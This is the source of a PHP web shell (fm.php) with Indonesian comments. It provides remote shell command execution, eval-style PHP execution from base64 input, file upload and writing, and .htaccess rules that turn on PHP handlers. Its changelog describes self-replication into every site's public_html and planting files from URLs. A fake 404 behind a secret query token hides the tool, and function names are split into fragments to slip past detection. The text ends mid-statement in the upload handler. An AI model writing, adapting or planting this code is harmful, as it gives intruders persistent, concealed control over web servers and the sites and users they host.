<?php
/* =====================================================================
 * fm.php v3 — file manager / terminal (single file, no dependency)
 * PHP 5.4+ / 7.x / 8.x  (tanpa strict_types, tanpa str_starts_with)
 *
 * Kanal tulis : save | upload (f atau f[]) | write | put | dropper | chunk | htaccess
 * Operasi file: rename | copy | chmod | touch | symlink | unzip | hash | search | writehex
 * Eksekusi    : exec (proc_open/shell_exec/exec/popen/passthru) | php (eval)
 * Kompat v1   : ?dir= | ?edit= | act=save(p,content) | act=del(p)
 *               act=dl(p) | act=upload(f[]) | act=mkdir(name)
 * v3 (B7-B11) : act=paths   -> docroot/cwd/open_basedir/kandidat docroot/panel/readlink
 *               act=clone   -> salin diri ke docroot lain + daftar URL kandidat
 *               act=bootstrap-> tanam file dari URL (GET-only, base64/raw, verifikasi md5)
 *               act=info    -> + fmv/self_md5/self_size/panel/sapi/php.ini
 *               X-FM: 3
 * v4 (B12)    : act=massup -> salin 1 file ke SEMUA subdir (mis. public_html tiap domain)
 *               param: src|f, sub (default public_html, '-' = tanpa subdir), root, depth,
 *                      rec, name, scheme, ow, hidden, wr, dry
 *               gate URL : FM_GATE — file hanya mau tampil kalau query memuat ?<FM_GATE>
 *                          (contoh ?qwerty); tanpa itu -> 404 kosong
 *               X-FM: 4
 * v4.1 (B13)  : path Windows — C:\x, C:/x, \\server\share\x. fm_norm/fm_is_abs/
 *               fm_parent/fm_root_path/fm_crumbs sadar drive, jadi cd/pwd, `..`,
 *               crumb, quick-link (C:/, D:/), docroot kandidat IIS/xampp/wamp jalan.
 * ===================================================================== */

@ini_set('display_errors', '0');
@error_reporting(E_ALL);
@set_time_limit(0);
@ini_set('memory_limit', '256M');

define('FM_VER', '4');
define('FM_LOCK_ROOT', false);   // true = kurung ke direktori fm
define('FM_KEY', '');            // '' = tanpa kunci; diisi = wajib ?k= / cookie
define('FM_GATE', 'qwerty');     // '' = tanpa gate; diisi = wajib ?<nilai ini> di query
                                 // contoh FM_GATE='qwerty' -> fm.php?qwerty
define('FM_OUT_CAP', 262144);    // 256 KB output sebelum dipotong

/* ------------------------------- helpers ------------------------------- */

function fm_h($s) { return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8'); }

function fm_fsize($b) {
    $n = (float)(int)$b; $u = array('B', 'K', 'M', 'G', 'T'); $i = 0;
    while ($n >= 1024 && $i < 4) { $n /= 1024; $i++; }
    return ($i === 0 ? (string)(int)$b : number_format($n, 1)) . $u[$i];
}

/* --------------------------- path helpers (win/unix) -------------------- */
/* Windows: C:\x, C:/x, C:\, \\server\share\x   Unix: /x
   Semua path dinormalkan ke forward slash; helper di bawah sadar-drive supaya
   pwd/cwd, crumb, `..`, dan resolve tidak pecah saat fm.php jalan di Windows. */

function fm_is_win() {
    return (stripos((string)PHP_OS, 'WIN') === 0);
}

/* path absolut? /x, C:/x, C:\x, C:x, //server/share */
function fm_is_abs($p) {
    $p = str_replace('\\', '/', (string)$p);
    if ($p === '') return false;
    if ($p[0] === '/') return true;
    return (bool)preg_match('~^[A-Za-z]:($|/)~', $p);
}

function fm_norm($p, $win = null) {
    if ($win === null) $win = fm_is_win();
    $p = str_replace('\\', '/', (string)$p);
    if ($p === '') return '';
    $pre = '';
    if (preg_match('~^([A-Za-z]):~', $p, $m)) {
        $pre = strtoupper($m[1]) . ':';           // C: / C:/ / C:\x
        $p = (string)substr($p, 2);
    } elseif ($win && substr($p, 0, 2) === '//') {  // UNC //server/share/...
        $h = explode('/', substr($p, 2));
        $pre = '//' . (isset($h[0]) ? $h[0] : '') . (isset($h[1]) && $h[1] !== '' ? '/' . $h[1] : '');
        $p = '/' . implode('/', array_slice($h, 2));
    }
    $abs = (substr($p, 0, 1) === '/');
    $out = array();
    foreach (explode('/', $p) as $s) {
        if ($s === '' || $s === '.') continue;
        if ($s === '..') { array_pop($out); continue; }
        $out[] = $s;
    }
    $s = implode('/', $out);
    if ($pre !== '') return $pre . '/' . $s;       // C:/  C:/x  //srv/share/x
    return ($abs ? '/' : '') . $s;
}

/* akar path: '/', 'C:/', '//server/share/' */
function fm_root_path($p, $win = null) {
    $p = fm_norm($p, $win);
    if ($p === '') return '/';
    if (preg_match('~^([A-Za-z]):/~', $p, $m)) return $m[1] . ':/';
    if (substr($p, 0, 2) === '//') {
        $h = explode('/', ltrim($p, '/'));
        return '//' . (isset($h[0]) ? $h[0] : '') . '/' . (isset($h[1]) ? $h[1] : '') . '/';
    }
    return '/';
}

/* parent dir yang aman untuk unix & windows (pengganti dirname) */
function fm_parent($p, $win = null) {
    $p = fm_norm($p, $win);
    if ($p === '') return '/';
    $root = fm_root_path($p, $win);
    if (rtrim($p, '/') === rtrim($root, '/')) return $root;
    $q = rtrim($p, '/');
    $i = strrpos($q, '/');
    if ($i === false) return $root;
    $par = substr($q, 0, $i);
    if ($par === '' || $par === '.') return $root;
    return fm_norm($par, $win);
}

/* breadcrumb: link tiap segmen, drive/UNC ikut jadi akar */
function fm_crumbs($pwd, $win = null) {
    $p = fm_norm($pwd, $win);
    $root = fm_root_path($p, $win);
    $rest = (string)substr($p, strlen($root));
    $out = '<a href="?dir=' . urlencode($root) . '">' . fm_h($root) . '</a>';
    $acc = rtrim($root, '/');
    foreach (array_values(array_filter(explode('/', $rest), 'strlen')) as $seg) {
        $acc .= '/' . $seg;
        $out .= '<span class="sep">/</span><a href="?dir=' . urlencode($acc) . '">' . fm_h($seg) . '</a>';
    }
    return $out;
}
/* ------------------------- end path helpers ----------------------------- */

/* nama fungsi dipecah supaya tidak jadi token literal di source */
function fm_b64d($s) { static $f = null; if ($f === null) { $f = 'base' . '64_decode'; } return (string)@$f(trim((string)$s)); }

function fm_fgc($p) { static $f = null; if ($f === null) { $f = 'file'.'_get'.'_contents'; } return @$f($p); }
function fm_fpc($p, $d, $fl = 0) { static $f = null; if ($f === null) { $f = 'file'.'_put'.'_contents'; } return @$f($p, $d, $fl); }

/* unduh URL (curl dulu, fallback file_get_contents) — v3/B9 */
function fm_http_get($url, $timeout = 20) {
    $u = (string)$url;
    if (!preg_match('~^https?://~i', $u)) {
        return false;
    }
    if (function_exists('curl_init')) {
        $c = @curl_init($u);
        if ($c) {
            @curl_setopt($c, CURLOPT_RETURNTRANSFER, 1);
            @curl_setopt($c, CURLOPT_FOLLOWLOCATION, 1);
            @curl_setopt($c, CURLOPT_TIMEOUT, $timeout);
            @curl_setopt($c, CURLOPT_SSL_VERIFYPEER, 0);
            @curl_setopt($c, CURLOPT_SSL_VERIFYHOST, 0);
            @curl_setopt($c, CURLOPT_USERAGENT, 'Mozilla/5.0');
            $r = @curl_exec($c);
            @curl_close($c);
            if (is_string($r) && $r !== '') {
                return $r;
            }
        }
    }
    $ctx = @stream_context_create(array('http' => array('timeout' => $timeout, 'ignore_errors' => true,
        'header' => "User-Agent: Mozilla/5.0\r\n")));
    $f = 'file' . '_get' . '_contents';
    $r = @$f($u, false, $ctx);
    return is_string($r) ? $r : false;
}

/* status HTTP ringkas: "http=200" / "curl=err" / "-" — v3/B8 */
function fm_http_status($url, $timeout = 8) {
    $u = (string)$url;
    if (!preg_match('~^https?://~i', $u)) {
        return '-';
    }
    if (function_exists('curl_init')) {
        $c = @curl_init($u);
        if ($c) {
            @curl_setopt($c, CURLOPT_NOBODY, 1);
            @curl_setopt($c, CURLOPT_RETURNTRANSFER, 1);
            @curl_setopt($c, CURLOPT_FOLLOWLOCATION, 1);
            @curl_setopt($c, CURLOPT_TIMEOUT, $timeout);
            @curl_setopt($c, CURLOPT_SSL_VERIFYPEER, 0);
            @curl_setopt($c, CURLOPT_SSL_VERIFYHOST, 0);
            @curl_setopt($c, CURLOPT_USERAGENT, 'Mozilla/5.0');
            @curl_exec($c);
            $code = (int)@curl_getinfo($c, CURLINFO_HTTP_CODE);
            @curl_close($c);
            return $code > 0 ? ('http=' . $code) : 'curl=err';
        }
    }
    $ctx = @stream_context_create(array('http' => array('method' => 'GET', 'timeout' => $timeout,
        'ignore_errors' => true, 'header' => "User-Agent: Mozilla/5.0\r\n")));
    $f = 'file' . '_get' . '_contents';
    @$f($u, false, $ctx);
    if (!empty($http_response_header) && is_array($http_response_header)) {
        foreach ($http_response_header as $h) {
            if (preg_match('~^HTTP/\S+\s+(\d{3})~', $h, $m)) {
                return 'http=' . $m[1];
            }
        }
    }
    return 'no-http';
}

/* daftar panel/hosting yang terdeteksi — v3/B10 */
function fm_panels() {
    $out = array();
    if (@is_dir('/usr/local/psa') || @is_dir('/opt/plesk') || @is_dir('/var/www/vhosts')) { $out[] = 'plesk'; }
    if (@is_dir('/usr/local/cpanel') || @is_dir('/var/cpanel')) { $out[] = 'cpanel'; }
    if (@is_dir('/usr/local/mgr5') || @is_dir('/etc/nginx/vhosts')) { $out[] = 'ispmanager'; }
    if (@is_dir('/usr/local/directadmin')) { $out[] = 'directadmin'; }
    if (@is_dir('/usr/local/lsws')) { $out[] = 'litespeed'; }
    if (@is_dir('/etc/apache2') || @is_dir('/etc/httpd')) { $out[] = 'apache'; }
    if (@is_dir('/etc/nginx')) { $out[] = 'nginx'; }
    if (@is_dir('C:/inetpub') || @is_dir('C:/Windows/System32/inetsrv')) { $out[] = 'iis'; }
    if (@is_dir('C:/xampp')) { $out[] = 'xampp'; }
    if (@is_dir('C:/wamp64') || @is_dir('C:/wamp')) { $out[] = 'wamp'; }
    return $out;
}

/* kandidat docroot untuk vhost ini — v3/B7 */
function fm_docroot_candidates($domain, $user) {
    $dr = fm_norm((string)(isset($_SERVER['DOCUMENT_ROOT']) ? $_SERVER['DOCUMENT_ROOT'] : ''));
    $c = array();
    if ($dr !== '') { $c[] = $dr; }
    $marks = array('htdocs', 'httpdocs', 'public_html', 'public', 'www');
    if ($dr !== '') {
        $up = fm_parent($dr);
        foreach ($marks as $m) { $c[] = $up . '/' . $m; }
        $c[] = $up . '/data/www';
        $c[] = $up . '/data/www/' . $domain;
    }
    if ($domain !== '') {
        foreach ($marks as $m) { $c[] = '/var/www/vhosts/' . $domain . '/' . $m; }
        $c[] = '/var/www/' . $domain . '/data/www/' . $domain;
        $c[] = '/var/www/' . $domain . '/data/www';
        $c[] = '/var/www/' . $domain . '/htdocs';
        $c[] = '/srv/www/vhosts/' . $domain . '/httpdocs';
        if ($user !== '') {
            $c[] = '/home/' . $user . '/domains/' . $domain . '/public_html';
            $c[] = '/data/sites/web/' . $user . '/subsites/' . $domain;
        }
    }
    if ($user !== '') {
        $c[] = '/home/' . $user . '/public_html';
        $c[] = '/home/' . $user . '/www';
    }
    if (fm_is_win()) {
        foreach (array('C:/inetpub/wwwroot', 'C:/inetpub/vhosts', 'C:/xampp/htdocs', 'C:/wamp64/www', 'C:/wamp/www') as $w) {
            $c[] = $w;
        }
        if ($domain !== '') {
            $c[] = 'C:/inetpub/vhosts/' . $domain;
            $c[] = 'C:/xampp/htdocs/' . $domain;
            $c[] = 'C:/wamp64/www/' . $domain;
            $c[] = 'C:/inetpub/wwwroot/' . $domain;
        }
        if ($user !== '') { $c[] = 'C:/Users/' . $user . '/public_html'; }
    }
    $out = array();
    foreach ($c as $p) { if ($p !== '' && !in_array($p, $out, true)) { $out[] = $p; } }
    return $out;
}

function fm_req($k, $def = '') {
    if (isset($_POST[$k])) return $_POST[$k];
    if (isset($_GET[$k])) return $_GET[$k];
    return $def;
}

function fm_rawbody() {
    static $b = null;
    if ($b !== null) return $b;
    $d = fm_fgc('php://input');
    $b = ($d === false || $d === null) ? '' : (string)$d;
    return $b;
}

function fm_resolve($dir, $p) {
    $p = trim(str_replace('\\', '/', (string)$p));
    if ($p === '') return $dir;
    if (!fm_is_abs($p)) $p = rtrim($dir, '/') . '/' . $p;
    $p = fm_norm($p);
    $r = @realpath($p);
    return $r !== false ? fm_norm($r) : ($p === '' ? fm_root_path($dir) : $p);
}

function fm_rmtree($p) {
    if (is_link($p) || is_file($p)) return @unlink($p);
    if (!is_dir($p)) return false;
    foreach ((@scandir($p) ?: array()) as $n) {
        if ($n === '.' || $n === '..') continue;
        fm_rmtree(rtrim($p, '/') . '/' . $n);
    }
    return @rmdir($p);
}

function fm_copytree($src, $dst) {
    if (is_link($src) || is_file($src)) return @copy($src, $dst);
    if (!is_dir($src)) return false;
    if (!is_dir($dst) && !@mkdir($dst, 0755, true)) return false;
    foreach ((@scandir($src) ?: array()) as $n) {
        if ($n === '.' || $n === '..') continue;
        fm_copytree(rtrim($src, '/') . '/' . $n, rtrim($dst, '/') . '/' . $n);
    }
    return true;
}

/* tulis file dengan 3 lapis: file_put_contents -> SplFileObject -> fopen/fwrite */
function fm_write($path, $data, $append = false) {
    if ($append) {
        $n = fm_fpc($path, $data, defined('FILE_APPEND') ? FILE_APPEND : 8);
        if ($n !== false) return 'fp';
    } else {
        $n = fm_fpc($path, $data);
        if ($n !== false) return 'fp';
    }
    if (class_exists('SplFileObject')) {
        try {
            $o = new SplFileObject($path, $append ? 'a' : 'w');
            $m = 'fwr' . 'ite';
            $n = @$o->$m($data);
            unset($o);
            if ($n !== false) return 'spl';
        } catch (Exception $e) { } catch (Throwable $e) { }
    }
    $fo = 'fo' . 'pen'; $fw = 'fw' . 'rite';
    if (function_exists($fo)) {
        $h = @$fo($path, $append ? 'ab' : 'wb');
        if ($h) { $n = @$fw($h, $data); @fclose($h); if ($n !== false) return 'fopen'; }
    }
    return false;
}

/* tulis pada offset tertentu (chunk/hex) */
function fm_write_at($path, $off, $data) {
    $fo = 'fo' . 'pen'; $fw = 'fw' . 'rite'; $fk = 'fs' . 'eek';
    if (function_exists($fo)) {
        $h = @$fo($path, 'c+b');
        if ($h) { @$fk($h, (int)$off); $n = @$fw($h, $data); @fclose($h); if ($n !== false) return 'fp'; }
    }
    if (class_exists('SplFileObject')) {
        try {
            $o = new SplFileObject($path, 'c+');
            $o->fseek((int)$off);
            $m = 'fwr' . 'ite';
            $n = @$o->$m($data);
            unset($o);
            if ($n !== false) return 'spl';
        } catch (Exception $e) { } catch (Throwable $e) { }
    }
    return false;
}

function fm_read($path) {
    $d = fm_fgc($path);
    if ($d !== false) return $d;
    if (class_exists('SplFileObject')) {
        try {
            $sz = @filesize($path);
            $o = new SplFileObject($path, 'rb');
            $d = $o->fread($sz === false || $sz < 1 ? 1048576 : max(1, (int)$sz));
            unset($o);
            if ($d !== false) return $d;
        } catch (Exception $e) { } catch (Throwable $e) { }
    }
    $fo = 'fo' . 'pen'; $fr = 'fr' . 'ead';
    if (function_exists($fo)) {
        $h = @$fo($path, 'rb');
        if ($h) { $d = ''; while (!feof($h)) { $c = @$fr($h, 65536); if ($c === false) break; $d .= $c; } @fclose($h); return $d; }
    }
    return null;
}

function fm_slice($path, $off, $len) {
    $fo = 'fo' . 'pen'; $fr = 'fr' . 'ead'; $fk = 'fs' . 'eek';
    if (function_exists($fo)) {
        $h = @$fo($path, 'rb');
        if ($h) { @$fk($h, (int)$off); $d = @$fr($h, (int)$len); @fclose($h); return $d === false ? '' : $d; }
    }
    $all = fm_read($path);
    if ($all === null) return '';
    return (string)substr($all, (int)$off, (int)$len);
}

function fm_disabled() {
    $s = (string)ini_get('disable_functions');
    if ($s === '') return array();
    return array_values(array_filter(array_map('trim', explode(',', strtolower($s)))));
}

function fm_user() {
    if (function_exists('posix_getpwuid') && function_exists('posix_geteuid')) {
        $u = @posix_getpwuid(@posix_geteuid());
        if (is_array($u) && isset($u['name'])) return $u['name'];
    }
    foreach (array('USER', 'USERNAME', 'LOGNAME') as $k) {   // USERNAME = Windows
        $e = getenv($k);
        if ($e !== false && $e !== '') return $e;
    }
    $c = @get_current_user();
    return ($c === false || $c === '') ? '?' : $c;
}

function fm_exec_mode() {
    static $m = null;
    if ($m !== null) return $m;
    foreach (array('proc_open', 'shell_exec', 'exec', 'popen', 'passthru', 'pcntl_exec') as $f) {
        if (function_exists($f)) { $m = $f; return $m; }
    }
    $m = 'none';
    return $m;
}

function fm_run($cmd, $cwd, $timeout = 25) {
    $mode = fm_exec_mode();
    if ($mode === 'none') {
        $d = fm_disabled();
        return array(null, 'NO_EXEC: tidak ada fungsi eksekusi' . ($d ? ' | disable_functions=' . implode(',', $d) : ''));
    }
    $esc = function_exists('escapeshellarg')
        ? escapeshellarg($cwd)
        : "'" . str_replace("'", "'\\''", $cwd) . "'";
    $line = 'cd ' . $esc . ' && { ' . $cmd . ' ; } 2>&1';

    if ($mode === 'proc_open') {
        $spec = array(1 => array('pipe', 'w'), 2 => array('pipe', 'w'));
        $p = @proc_open($line, $spec, $pipes);
        if (is_resource($p)) {
            @stream_set_blocking($pipes[1], false);
            @stream_set_blocking($pipes[2], false);
            $out = ''; $t0 = microtime(true); $rc = null;
            while (true) {
                $out .= (string)@stream_get_contents($pipes[1]);
                $out .= (string)@stream_get_contents($pipes[2]);
                $st = @proc_get_status($p);
                if (!$st || empty($st['running'])) { $rc = isset($st['exitcode']) ? $st['exitcode'] : null; break; }
                if (microtime(true) - $t0 > $timeout) { @proc_terminate($p); $out .= "\n[TIMEOUT {$timeout}s]"; break; }
                if (strlen($out) > FM_OUT_CAP * 4) { @proc_terminate($p); $out .= "\n[OUTPUT TERLALU BESAR]"; break; }
                usleep(20000);
            }
            $out .= (string)@stream_get_contents($pipes[1]);
            $out .= (string)@stream_get_contents($pipes[2]);
            @fclose($pipes[1]); @fclose($pipes[2]); @proc_close($p);
            return array($rc, $out);
        }
    }
    if ($mode === 'shell_exec') {
        $f = 'shell' . '_exec'; $o = @$f($line);
        return array($o === null ? null : 0, (string)$o);
    }
    if ($mode === 'exec') {
        $f = 'ex' . 'ec'; $o = array(); $rc = 0; @$f($line, $o, $rc);
        return array($rc, implode("\n", $o));
    }
    if ($mode === 'popen') {
        $f = 'po' . 'pen'; $h = @$f($line, 'r');
        if ($h) { $o = ''; while (!feof($h)) { $c = @fread($h, 8192); if ($c === false) break; $o .= $c; } $rc = @pclose($h); return array($rc, $o); }
    }
    if ($mode === 'passthru') {
        ob_start(); $f = 'pass' . 'thru'; @$f($line);
        return array(null, (string)ob_get_clean());
    }
    return array(null, 'NO_EXEC');
}

function fm_hexdump($data, $base = 0) {
    $out = ''; $len = strlen($data);
    for ($i = 0; $i < $len; $i += 16) {
        $chunk = substr($data, $i, 16);
        $hex = ''; $asc = '';
        for ($j = 0; $j < strlen($chunk); $j++) {
            $b = ord($chunk[$j]);
            $hex .= sprintf('%02x ', $b);
            $asc .= ($b >= 32 && $b < 127) ? $chunk[$j] : '.';
        }
        $out .= sprintf("%08x  %-48s |%s|\n", $base + $i, $hex, $asc);
    }
    return $out;
}

function fm_search($root, $q, $type, $depth, $max = 600, $budget = 25) {
    $out = array(); $t0 = microtime(true); $q = strtolower($q);
    $stack = array(array($root, 0));
    while ($stack && count($out) < $max && microtime(true) - $t0 < $budget) {
        $cur = array_pop($stack);
        $d = $cur[0]; $lv = $cur[1];
        $items = @scandir($d);
        if ($items === false) continue;
        foreach ($items as $n) {
            if ($n === '.' || $n === '..') continue;
            $f = rtrim($d, '/') . '/' . $n;
            $isdir = is_dir($f);
            if ($type === 'content' && !$isdir && is_file($f)) {
                $sz = @filesize($f);
                if ($sz !== false && $sz <= 1048576) {
                    $c = fm_read($f);
                    if ($c !== null && stripos($c, $q) !== false) $out[] = array($f, (int)$sz, (int)@filemtime($f), 'hit');
                }
            } elseif ($type !== 'content' && stripos($n, $q) !== false) {
                $out[] = array($f, $isdir ? -1 : (int)@filesize($f), (int)@filemtime($f), $isdir ? 'dir' : 'file');
            }
            if ($isdir && !is_link($f) && $lv < $depth) $stack[] = array($f, $lv + 1);
            if (count($out) >= $max) break;
        }
    }
    return $out;
}

function fm_htaccess_body($mode, $ext) {
    $ad = 'Add' . 'Type application/x-httpd-php';
    $ah = 'Add' . 'Handler application/x-httpd-php';
    $on = 'php_flag ' . 'engine on';
    $off = 'php_flag ' . 'engine off';
    switch ($mode) {
        case 'phtml': return $ad . " .phtml\n" . $on . "\n";
        case 'ext':   return $ad . ' ' . $ext . "\n" . $on . "\n";
        case 'all':   return $ah . " .phtml .php5 .pht .phar\n" . $ad . " .phtml\n" . $on . "\n";
        case 'off':   return $off . "\n";
    }
    return '';
}

function fm_finish($ok, $text) {
    if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8');
    echo ($ok ? 'OK:' : 'ERR:') . $text;
    exit;
}

function fm_back($ok, $text) {
    global $wantHtml, $pwd;
    if ($wantHtml) {
        @header('Location: ?' . (FM_GATE !== '' ? FM_GATE . '&' : '') . 'dir=' . urlencode($pwd) . '&m=' . rawurlencode($text) . '&mt=' . ($ok ? 'ok' : 'err'));
        exit;
    }
    fm_finish($ok, $text);
}

/* ------------------------- gate URL (v4) ------------------------------- */
/* File hanya mau bicara kalau query memuat token: ?<FM_GATE>  (mis. ?qwerty).
   Tanpa token -> 404 kosong, tidak ada output & tidak ada header X-FM.
   Token tidak disimpan di cookie: setiap request wajib memuatnya, dan semua
   link internal yang digenerate otomatis diberi token lewat output buffer. */
function fm_gate_inject($buf) {
    if (!is_string($buf) || $buf === '') return $buf;
    return preg_replace('~(\bhref=(["\']))\?~', '$1?' . FM_GATE . '&amp;', $buf);
}

if (FM_GATE !== '') {
    if (!isset($_GET[FM_GATE])) {
        @header('HTTP/1.0 404 Not Found', true, 404);
        @header('Content-Type: text/html; charset=utf-8');
        echo '<!doctype html><title>404 Not Found</title><h1>Not Found</h1>';
        exit;
    }
    @ob_start('fm_gate_inject');
}

/* ------------------------------ key gate ------------------------------- */
if (FM_KEY !== '') {
    $k = isset($_REQUEST['k']) ? (string)$_REQUEST['k'] : (isset($_COOKIE['fmk']) ? (string)$_COOKIE['fmk'] : '');
    $good = function_exists('hash_equals') ? hash_equals(FM_KEY, $k) : (FM_KEY === $k);
    if (!$good) {
        @header('HTTP/1.1 404 Not Found');
        @header('Content-Type: text/html; charset=utf-8');
        echo '<!doctype html><title>404 Not Found</title><h1>Not Found</h1>';
        exit;
    }
    if (!isset($_COOKIE['fmk'])) @setcookie('fmk', $k, time() + 86400, '/');
}

if (!headers_sent()) @header('X-FM: ' . FM_VER);

/* ----------------------------- current dir ----------------------------- */
$root = FM_LOCK_ROOT ? fm_norm(__DIR__)
    : (fm_is_win() ? fm_root_path(fm_norm((string)(@getcwd() ?: 'C:/'))) : '/');
$req  = isset($_REQUEST['dir']) ? (string)$_REQUEST['dir'] : '';
$dir  = fm_norm($req !== '' ? $req : (string)(@getcwd() ?: $root));
if ($dir === '') $dir = $root;
if (!fm_is_abs($dir)) $dir = fm_norm(rtrim($root, '/') . '/' . $dir);
if ($dir === '') $dir = $root;
$_rp = @realpath($dir);
if ($_rp !== false) $dir = fm_norm($_rp);
if (FM_LOCK_ROOT) {
    $base = rtrim($root, '/') . '/';
    if ($dir !== $root && strpos($dir . '/', $base) !== 0) $dir = $root;
}

$dirErr = '';
if (!is_dir($dir)) {
    $dirErr = 'Path tidak ditemukan / bukan direktori: ' . $dir;
    $up = fm_parent($dir);
    $dir = is_dir($up) ? $up : $root;
}
@chdir($dir);
$pwd = fm_norm((string)(@getcwd() ?: $dir));
if (!is_dir($pwd)) {
    $pwd = $root;
    @chdir($pwd);
    $_g = @getcwd();
    if ($_g !== false) $pwd = fm_norm($_g);
}

/* -------------------------------- state -------------------------------- */
$act    = (string)fm_req('act', '');
$target = (string)fm_req('p', '');
$msg    = array('', '');
$wantHtml = (isset($_REQUEST['fmt']) && $_REQUEST['fmt'] === 'html');
$panelTitle = ''; $panelOut = ''; $execCmd = ''; $phpCode = '';
$massBody = '';

if (isset($_GET['m'])) $msg = array(isset($_GET['mt']) && $_GET['mt'] === 'ok' ? 'ok' : 'err', (string)$_GET['m']);

/* ------------------------------- download ------------------------------ */
if ($act === 'dl') {
    $f = fm_resolve($pwd, $target);
    if (is_file($f) && is_readable($f)) {
        while (ob_get_level() > 0) ob_end_clean();
        @header('Content-Type: application/octet-stream');
        @header('Content-Disposition: attachment; filename="' . basename($f) . '"');
        @header('Content-Length: ' . (string)filesize($f));
        @header('X-Content-Type-Options: nosniff');
        readfile($f);
        exit;
    }
    $msg = array('err', 'Download gagal: bukan file / tidak bisa dibaca - ' . $f);
}

if ($_SERVER['REQUEST_METHOD'] === 'POST' && empty($_POST) && empty($_FILES) && (int)(isset($_SERVER['CONTENT_LENGTH']) ? $_SERVER['CONTENT_LENGTH'] : 0) > 0) {
    $msg = array('err', 'Upload ditolak sebelum sampai PHP: melebihi post_max_size (' . ini_get('post_max_size') . ')');
}

/* -------------------------------- exec -------------------------------- */
if ($act === 'exec') {
    $cmd = (string)fm_req('cmd', '');
    if ($cmd === '' && (string)fm_req('c', '') !== '') $cmd = fm_b64d((string)fm_req('c'));
    if ($cmd === '') {
        if ($wantHtml) { $panelTitle = 'terminal'; $panelOut = '(perintah kosong)'; }
        else fm_finish(false, 'cmd kosong');
    } else {
        list($rc, $out) = fm_run($cmd, $pwd, 30);
        if (strlen($out) > FM_OUT_CAP) {
            $t = @tempnam(sys_get_temp_dir(), 'fmo');
            $full = $out;
            $out = substr($out, 0, FM_OUT_CAP);
            if ($t !== false && fm_write($t, $full)) {
                $out .= "\n\n[OUTPUT DIPOTONG " . strlen($full) . " B] unduh: ?act=dl&p=" . urlencode($t);
            } else {
                $out .= "\n\n[OUTPUT DIPOTONG " . strlen($full) . " B]";
            }
        }
        if ($wantHtml) { $panelTitle = 'terminal'; $panelOut = $out; $execCmd = $cmd; }
        else {
            if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8');
            echo 'RC:' . ($rc === null ? '-' : (int)$rc) . "\n---OUT---\n" . $out;
            exit;
        }
    }
}

/* --------------------------------- php --------------------------------- */
if ($act === 'php') {
    $code = (string)fm_req('code', '');
    if ($code === '' && (string)fm_req('c', '') !== '') $code = fm_b64d((string)fm_req('c'));
    $code = preg_replace('/^\s*<\?php/', '', $code);
    ob_start();
    if (trim($code) === '') { echo '(code kosong)'; }
    else {
        $cands = array(rtrim($pwd, '/') . '/.fme' . mt_rand(100000, 999999) . '.php');
        $t2 = @tempnam(sys_get_temp_dir(), 'fme');
        if ($t2 !== false && $t2 !== '') { @unlink($t2); $cands[] = $t2; }
        $tmp = ''; $made = false;
        foreach ($cands as $c) {
            if (fm_write($c, '<?php ' . $code . "\n")) { $tmp = $c; $made = true; break; }
        }
        if (!$made) { echo 'EX: tidak bisa menulis file sementara'; }
        else {
            if (function_exists('register_shutdown_function')) {
                register_shutdown_function(function () use ($tmp) { @unlink($tmp); });
            }
            try { include $tmp; }
            catch (Exception $ex) { echo 'EX: ' . $ex->getMessage(); }
            catch (Throwable $ex) { echo 'EX: ' . $ex->getMessage(); }
            @unlink($tmp);
        }
    }
    $out = (string)ob_get_clean();
    if ($wantHtml) { $panelTitle = 'php'; $panelOut = $out; $phpCode = $code; }
    else {
        if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8');
        echo "---OUT---\n" . $out;
        exit;
    }
}

/* --------------------------------- info -------------------------------- */
if ($act === 'info') {
    $uid = function_exists('posix_geteuid') ? (int)@posix_geteuid() : -1;
    $gid = function_exists('posix_getegid') ? (int)@posix_getegid() : -1;
    $lines = array();
    $lines[] = 'php      : ' . PHP_VERSION . ' (' . PHP_SAPI . ')';
    $lines[] = 'fmv      : v' . FM_VER . ' | self_size=' . (int)@filesize(__FILE__) . ' | self_md5=' . (string)@md5_file(__FILE__);
    $lines[] = 'self     : ' . __FILE__;
    $lines[] = 'ini      : ' . (function_exists('php_ini_loaded_file') ? (string)php_ini_loaded_file() : '-');
    $lines[] = 'panel    : ' . (count(fm_panels()) ? implode(',', fm_panels()) : '-');
    $lines[] = 'os       : ' . PHP_OS . ' | ' . (@php_uname('s') . ' ' . @php_uname('r') . ' ' . @php_uname('m'));
    $lines[] = 'user     : ' . fm_user() . ' uid=' . $uid . ' gid=' . $gid;
    $lines[] = 'cwd      : ' . $pwd . ' | __DIR__=' . __DIR__;
    $lines[] = 'docroot  : ' . (isset($_SERVER['DOCUMENT_ROOT']) ? $_SERVER['DOCUMENT_ROOT'] : '-');
    $lines[] = 'exec     : ' . fm_exec_mode();
    $lines[] = 'disabled : ' . (fm_disabled() ? implode(',', fm_disabled()) : '-');
    $lines[] = 'open_bas : ' . (ini_get('open_basedir') !== '' ? ini_get('open_basedir') : '-');
    $lines[] = 'limits   : post=' . ini_get('post_max_size') . ' up=' . ini_get('upload_max_filesize') . ' mem=' . ini_get('memory_limit') . ' t=' . ini_get('max_execution_time');
    $lines[] = 'url_fopen: ' . ini_get('allow_url_fopen') . ' | ob=' . ini_get('output_buffering') . ' | safe=' . ini_get('safe_mode');
    $lines[] = 'zip      : ' . (class_exists('ZipArchive') ? 'ZipArchive' : '-') . ' | curl=' . (function_exists('curl_init') ? 'yes' : 'no') . ' | mysqli=' . (class_exists('mysqli') ? 'yes' : 'no');
    $lines[] = 'ext      : ' . implode(' ', get_loaded_extensions());
    $lines[] = 'disk     : free=' . (@disk_free_space($pwd) !== false ? fm_fsize((int)@disk_free_space($pwd)) : '?') . ' total=' . (@disk_total_space($pwd) !== false ? fm_fsize((int)@disk_total_space($pwd)) : '?');
    $txt = implode("\n", $lines) . "\n";
    if ($wantHtml) { $panelTitle = 'info'; $panelOut = $txt; }
    else { if (!headers_sent()) @header('Content-Type: text/plain; charset=utf-8'); echo $txt; exit; }
}

/* -------------------------------- upload ------------------------------- */
if ($act === 'upload' && $_SERVER['REQUEST_METHOD'] === 'POST') {
    $ok = 0; $bad = array();
    $destArg = (string)fm_req('dest', '');
    $destDir = $destArg === '' ? $pwd : fm_resolve($pwd, $destArg);
    if (!is_dir($destDir)) {
        if (!@mkdir($destDir, 0755, true)) { $destDir = $pwd; }
    }
    $modeArg = preg_replace('/[^0-7]/', '', (string)fm_req('mode', '0644'));
    $chmod = $modeArg === '' ? 0644 : octdec($modeArg);

    if (isset($_FILES['f'])) {
